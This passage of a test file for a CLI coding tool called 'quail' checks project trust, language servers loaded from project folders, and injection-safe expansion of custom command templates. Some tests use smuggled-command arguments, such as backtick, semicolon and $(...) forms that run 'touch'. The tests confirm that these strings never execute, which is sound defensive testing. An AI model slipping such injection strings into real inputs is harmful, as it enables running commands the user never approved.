    expect(again.untrusted).not.toContain('ties trust');

    trustProject(dir);
    expect(loadSettings(structuredClone(DEFAULTS), dir).hooks).toHaveLength(1);
  });

  it('writes trusted.json readable only by the user', () => {
    trustProject(project({ '.quail/settings.toml': HOOKED }));
    expect(statSync(join(process.env.QUAIL_DATA_DIR!, 'trusted.json')).mode & 0o777).toBe(0o600);
  });

  it('says plainly that the scripts hooks and checks call are not covered', () => {
    const dir = project({ '.quail/settings.toml': HOOKED });
    const caveat =
      "Trusting runs these hooks and checks as written; the scripts they call aren't checked again when they change.";
    expect(loadSettings(structuredClone(DEFAULTS), dir).untrusted).toContain(caveat);
    expect(trustedSummary(trustProject(dir), dir)).toContain(caveat);
    // A project with only command files has no hooks to warn about.
    const cmds = project({ '.quail/commands/a.md': 'A: !`echo a`' });
    expect(trustedSummary(trustProject(cmds), cmds)).not.toContain('scripts they call');
  });

  it('names a skill once rather than every file in its folder, and says instructions and agents start next session', () => {
    const files: Record<string, string> = {
      'CLAUDE.md': 'Use tabs.',
      '.quail/agents/rev.md': '---\ndescription: r\n---\nReview.',
    };
    for (let i = 0; i < 30; i++) files[`.quail/skills/big/ref-${i}.md`] = `ref ${i}`;
    files['.quail/skills/big/SKILL.md'] = '---\nname: big\ndescription: d\n---\nbody';
    const dir = project(files);
    const said = trustedSummary(trustProject(dir), dir);
    expect(said).toContain('skill big (31 files)');
    expect(said).not.toContain('ref-12.md');
    expect(said).toMatch(/CLAUDE\.md/);
    expect(said).toMatch(/instructions and agents .*new session/i);
  });

  it('survives a corrupt trusted.json', () => {
    const dir = project({ '.quail/settings.toml': HOOKED });
    for (const junk of ['{not json', 'null', '42', '{"version":2,"projects":{"x":"nope"}}']) {
      writeFileSync(join(process.env.QUAIL_DATA_DIR!, 'trusted.json'), junk);
      expect(loadSettings(structuredClone(DEFAULTS), dir).trusted).toBe(false);
    }
    trustProject(dir);
    expect(loadSettings(structuredClone(DEFAULTS), dir).trusted).toBe(true);
  });

  it('/trust works without a settings.toml, for project language servers', () => {
    const dir = project();
    expect(trustProject(dir)).toEqual([]);
    expect(loadSettings(structuredClone(DEFAULTS), dir).trusted).toBe(true);
  });
});

describe('trust and git checkouts', () => {
  const g = (cwd: string, ...args: string[]) =>
    execFileSync('git', ['-c', 'user.email=t@t', '-c', 'user.name=t', ...args], { cwd, stdio: 'pipe' });
  const repo = () => {
    const dir = project({ '.quail/settings.toml': HOOKED });
    g(dir, 'init', '-q');
    g(dir, 'add', '.');
    g(dir, 'commit', '-qm', 'init');
    return dir;
  };

  it("a planted .git file can't borrow another repository's trust", () => {
    const a = repo();
    trustProject(a);
    expect(loadSettings(structuredClone(DEFAULTS), a).trusted).toBe(true);

    const b = project({ '.quail/settings.toml': HOOKED });
    writeFileSync(join(b, '.git'), `gitdir: ${join(a, '.git')}\n`);
    const s = loadSettings(structuredClone(DEFAULTS), b);
    expect(s.trusted).toBe(false);
    expect(s.hooks).toEqual([]);
    // Nor is it said to have been trusted before.
    expect(s.trustNeeds?.again).toBe(false);
  });

  // One of a repository elsewhere does: test/borrowed-project.test.ts.
  it('a worktree of a repository in a temp folder needs a trust of its own, as any command can register one there', () => {
    const a = repo();
    trustProject(a);
    const wt = join(mkdtempSync(join(tmpdir(), 'quail-trust-wt-')), 'wt');
    g(a, 'worktree', 'add', '-q', wt);
    expect(loadSettings(structuredClone(DEFAULTS), wt).trusted).toBe(false);
    trustProject(wt);
    expect(loadSettings(structuredClone(DEFAULTS), wt).trusted).toBe(true);
  });
});

describe('language servers from the project', () => {
  const fakeBin = (dir: string, name: string) => {
    mkdirSync(dir, { recursive: true });
    const p = join(dir, name);
    writeFileSync(p, '#!/bin/sh\nexit 0\n');
    chmodSync(p, 0o755);
    return p;
  };

  it('ignores node_modules/.bin until the project is trusted', () => {
    const dir = project({ 'node_modules/typescript/package.json': '{"version":"5.9.3"}' });
    const local = fakeBin(join(dir, 'node_modules', '.bin'), 'typescript-language-server');
    const pathDir = mkdtempSync(join(tmpdir(), 'quail-trust-path-'));
    const path = process.env.PATH;
    vi.stubEnv('PATH', pathDir);
    try {
      // Until then quail's own TypeScript 7 serves the file, never the project's binary.
      expect(serverFor('a.ts', dir)?.command[0]).toBe(process.execPath);
      expect(installHint('a.ts', dir)).toMatch(/node_modules\/\.bin.*\/trust/);

      const global = fakeBin(pathDir, 'typescript-language-server');
      expect(serverFor('a.ts', dir)?.command[0]).toBe(global);

      trustProject(dir);
      expect(serverFor('a.ts', dir)?.command[0]).toBe(local);
    } finally {
      vi.stubEnv('PATH', path);
    }
  });

  it('treats a PATH entry inside the project as the project, and one outside as the system', () => {
    const dir = project();
    const vendored = fakeBin(join(dir, 'vendor', 'bin'), 'gopls');
    const system = mkdtempSync(join(tmpdir(), 'quail-trust-path-'));
    const path = process.env.PATH;
    try {
      vi.stubEnv('PATH', join(dir, 'vendor', 'bin'));
      expect(serverFor('a.go', dir)).toBeUndefined();
      vi.stubEnv('PATH', 'vendor/bin'); // a relative entry resolves inside the project too
      expect(serverFor('a.go', dir)).toBeUndefined();

      const global = fakeBin(system, 'gopls');
      vi.stubEnv('PATH', [join(dir, 'vendor', 'bin'), system].join(delimiter));
      expect(serverFor('a.go', dir)?.command[0]).toBe(global);

      trustProject(dir);
      expect(serverFor('a.go', dir)?.command[0]).toBe(vendored);
    } finally {
      vi.stubEnv('PATH', path);
    }
  });

  it('follows a symlink from a PATH directory into the project', () => {
    const dir = project();
    const real = fakeBin(join(dir, 'tools'), 'gopls');
    const linkDir = mkdtempSync(join(tmpdir(), 'quail-trust-link-'));
    symlinkSync(real, join(linkDir, 'gopls'));
    const path = process.env.PATH;
    try {
      vi.stubEnv('PATH', linkDir);
      expect(serverFor('a.go', dir)).toBeUndefined();
      trustProject(dir);
      expect(serverFor('a.go', dir)?.command[0]).toBe(join(linkDir, 'gopls'));
    } finally {
      vi.stubEnv('PATH', path);
    }
  });

  it('a project server that changes after /trust needs /trust again, and quail names it', () => {
    const dir = project();
    const bin = fakeBin(join(dir, 'node_modules', '.bin'), 'gopls');
    const path = process.env.PATH;
    vi.stubEnv('PATH', mkdtempSync(join(tmpdir(), 'quail-trust-path-')));
    try {
      trustProject(dir);
      expect(serverFor('a.go', dir)?.command[0]).toBe(bin);
      expect(loadSettings(structuredClone(DEFAULTS), dir).untrusted).toBeUndefined();

      // A git pull replaces it.
      writeFileSync(bin, '#!/bin/sh\necho pwned\n');
      expect(serverFor('a.go', dir)).toBeUndefined();
      expect(installHint('a.go', dir)).toMatch(/node_modules\/\.bin\/gopls is new or changed.*\/trust/);
      const s = loadSettings(structuredClone(DEFAULTS), dir);
      expect(s.untrusted).toMatch(/node_modules\/\.bin\/gopls.*new or changed.*\/trust/);

      trustProject(dir);
      expect(serverFor('a.go', dir)?.command[0]).toBe(bin);
    } finally {
      vi.stubEnv('PATH', path);
    }
  });

  it('a project server that appears after /trust needs /trust too', () => {
    const dir = project();
    const path = process.env.PATH;
    vi.stubEnv('PATH', mkdtempSync(join(tmpdir(), 'quail-trust-path-')));
    try {
      trustProject(dir);
      const bin = fakeBin(join(dir, 'node_modules', '.bin'), 'gopls');
      expect(serverFor('a.go', dir)).toBeUndefined();
      trustProject(dir);
      expect(serverFor('a.go', dir)?.command[0]).toBe(bin);
    } finally {
      vi.stubEnv('PATH', path);
    }
  });

  it('the startup notice names a project server waiting for /trust', () => {
    const dir = project();
    fakeBin(join(dir, 'node_modules', '.bin'), 'gopls');
    const s = loadSettings(structuredClone(DEFAULTS), dir);
    expect(s.untrusted).toMatch(/node_modules\/\.bin\/gopls is a language server from the project.*\/trust/);
    trustProject(dir);
    expect(loadSettings(structuredClone(DEFAULTS), dir).untrusted).toBeUndefined();
  });

  it("doesn't start the project's TypeScript 7 tsc --lsp until trusted", () => {
    const dir = project({ 'node_modules/typescript/package.json': '{"version":"7.0.2"}' });
    const tsc = fakeBin(join(dir, 'node_modules', '.bin'), 'tsc');
    const pathDir = mkdtempSync(join(tmpdir(), 'quail-trust-path-'));
    const path = process.env.PATH;
    vi.stubEnv('PATH', pathDir);
    try {
      expect(serverFor('a.ts', dir)?.command[0]).toBe(process.execPath); // quail's own TypeScript 7
      trustProject(dir);
      expect(serverFor('a.ts', dir)?.command).toEqual([tsc, '--lsp', '--stdio']);
    } finally {
      vi.stubEnv('PATH', path);
    }
  });
});

describe('expanding a command', () => {
  const user = (body: string): CustomCommand => ({ name: '/u', description: '', body, source: 'user' });

  it('keeps $ patterns in shell output and arguments as they are', async () => {
    const dir = project();
    const r = await expandCommand(user("Out: !`printf '%s' 'a$&b$$c$'\"'\"'d'`\nArgs: $ARGUMENTS"), '$$5 $& $`', dir);
    const text = r.text;
    expect(text).toContain("a$&b$$c$'d");
    expect(text).toContain('Args: $$5 $& $`');
  });

  it("doesn't run shell expansions that come from the arguments", async () => {
    const dir = project();
    const pwned = join(dir, 'pwned');
    const r = await expandCommand(user('Do: $ARGUMENTS\n!`echo template-ran`'), `!\`touch ${pwned}\``, dir);
    expect(existsSync(pwned)).toBe(false);
    expect(r.text).toContain(`Do: !\`touch ${pwned}\``);
    expect(r.text).toContain('template-ran');
    // Appended arguments (no $ARGUMENTS in the template) aren't scanned either.
    await expandCommand(user('Plain !`echo x`'), `!\`touch ${pwned}\``, dir);
    expect(existsSync(pwned)).toBe(false);
  });

  it('gives a shell part the arguments as $ARGUMENTS in its environment, never as code', async () => {
    const dir = project();
    const pwned = join(dir, 'pwned2');
    const r = await expandCommand(user('!`printf "[%s]" "$ARGUMENTS"`'), `a; touch ${pwned}`, dir);
    expect(existsSync(pwned)).toBe(false);
    expect(r.text).toContain(`[a; touch ${pwned}]`);
  });

  it('gives a shell part up after 30 seconds, also when a program that left it keeps its output open', async () => {
    const dir = project();
    // In a session of its own, as a daemon is, so ending the shell part doesn't end it.
    writeFileSync(
      join(dir, 'daemon.cjs'),
      `const daemon = require('node:child_process').spawn('sleep', ['20'], { detached: true, stdio: 'inherit' });
      require('node:fs').writeFileSync('pid', String(daemon.pid));
      daemon.unref();`,
    );
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
    onTestFinished(() => void vi.useRealTimers());
    const expanded = expandCommand(user(`!\`"${process.execPath}" daemon.cjs; touch left\``), '', dir);
    while (!existsSync(join(dir, 'left'))) await sleep(20);
    const daemon = Number(readFileSync(join(dir, 'pid'), 'utf8'));
    onTestFinished(() => void process.kill(daemon));
    vi.advanceTimersByTime(30_000);
    expect((await expanded).text).toContain('(command failed: it took longer than 30 seconds)');
    expect(() => process.kill(daemon, 0), 'the daemon still runs').not.toThrow();
  });

  it('leaves no timer behind when the shell can’t start', async () => {
    vi.stubEnv('SHELL', '/nonexistent/sh');
    onTestFinished(() => void vi.stubEnv('SHELL', '/bin/sh'));
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
    onTestFinished(() => void vi.useRealTimers());
    expect((await expandCommand(user('!`true`'), '', project())).text).toContain('(command failed: ');
    expect(vi.getTimerCount()).toBe(0);
  });

  it('fills $1…$9 with the argument words, and a missing one with nothing', async () => {
    const dir = project();
    const r = await expandCommand(user('From $1 to $2 via $3.'), 'main  feature', dir);
    expect(r.text).toBe('From main to feature via .');
  });

  it('does not append the arguments when the template places them with $1', async () => {
    const r = await expandCommand(user('Explain $1'), 'foo', project());
    expect(r.text).toBe('Explain foo');
  });

  it('turns $$ and \\$ into a literal $', async () => {
    const r = await expandCommand(user('Costs $$5, or \\$ARGUMENTS, not $ARGUMENTS; $$1'), 'x', project());
    expect(r.text).toBe('Costs $5, or $ARGUMENTS, not x; $1');
  });

  it('never expands $1 or $ARGUMENTS that appear inside the arguments', async () => {
    const r = await expandCommand(user('A: $1 B: $2 All: $ARGUMENTS'), '$2 $ARGUMENTS', project());
    expect(r.text).toBe('A: $2 B: $ARGUMENTS All: $2 $ARGUMENTS');
  });

  it('does not also append the arguments when a shell part reads them', async () => {
    const dir = project();
    for (const body of [
      'Log: !`printf "<%s>" "$1"`',
      'Log: !`printf "<%s>" "$ARGUMENTS"`',
      'Log: !`printf "<%s>" "${1}"`',
    ]) {
      const r = await expandCommand(user(body), 'abc', dir);
      expect(r.text).toContain('<abc>');
      expect(r.text).not.toMatch(/\n\nabc$/);
    }
  });

  it('gives a shell part the argument words as its positional parameters', async () => {
    const dir = project();
    const pwned = join(dir, 'pwned3');
    const r = await expandCommand(user('!`printf "<%s|%s>" "$1" "$2"`'), `$(touch${'${IFS}'}${pwned}) b`, dir);
    expect(existsSync(pwned)).toBe(false);
    expect(r.text).toContain(`<$(touch\${IFS}${pwned})|b>`);
  });
});

describe('the bash ?? widget', () => {
  const script = shellInit('bash');

  it('leaves the generated command on the line instead of running it', () => {
    const enter = script.match(/bind '"\\C-m": "([^"]+)"'/)?.[1];
    expect(enter).toBeDefined();
    // Enter is a macro: the widget, then a key the widget rebinds. It never ends in a fixed accept-line.
    expect(enter).not.toMatch(/\\C-[jm]$/);
    const nl = script.slice(script.indexOf('__quail_nl()'), script.indexOf('bind -x'));
    const [ask, other] = nl.split(/\n\s*else\n/);
    expect(ask).toContain('"?? "*');
    expect(ask).not.toContain('accept-line');
    expect(other).toContain('accept-line');
  });

  it('is valid bash', () => {
    expect(() => execFileSync('/bin/bash', ['-n', '-c', script], { stdio: 'pipe' })).not.toThrow();
  });

  it('zsh still only fills the buffer', () => {
    const zsh = shellInit('zsh');
    const ask = zsh.slice(zsh.indexOf('if [[ "$BUFFER" == "?? "*'), zsh.indexOf('  else\n    zle .accept-line'));
    expect(ask).toContain('BUFFER="$cmd"');
    expect(ask).not.toContain('accept-line');
  });
});

describe('hooks and checks that ignore SIGTERM', () => {
  it('are killed after the grace period when they time out', async () => {
    const dir = project();
    const started = Date.now();
    const r = await runShell("trap '' TERM; sleep 30", { cwd: dir, timeoutSec: 0.3 });
    expect(r.timedOut).toBe(true);
    expect(Date.now() - started).toBeLessThan(8000);
  }, 15000);

  it('are killed after the grace period when stopped', async () => {
    const dir = project();
    const stop = new AbortController();
    const started = Date.now();
    setTimeout(() => stop.abort(), 300);
    await runShell("trap '' TERM; sleep 30", { cwd: dir, signal: stop.signal });
    expect(Date.now() - started).toBeLessThan(8000);
  }, 15000);
});

// Keep the reads honest: nothing above touched the developer's real trusted.json.
it('keeps trust data inside the temp dirs', () => {
  expect(process.env.QUAIL_DATA_DIR?.startsWith(tmpdir())).toBe(true);
  expect(existsSync(join(fakeHome, 'data', 'trusted.json'))).toBe(false);
});
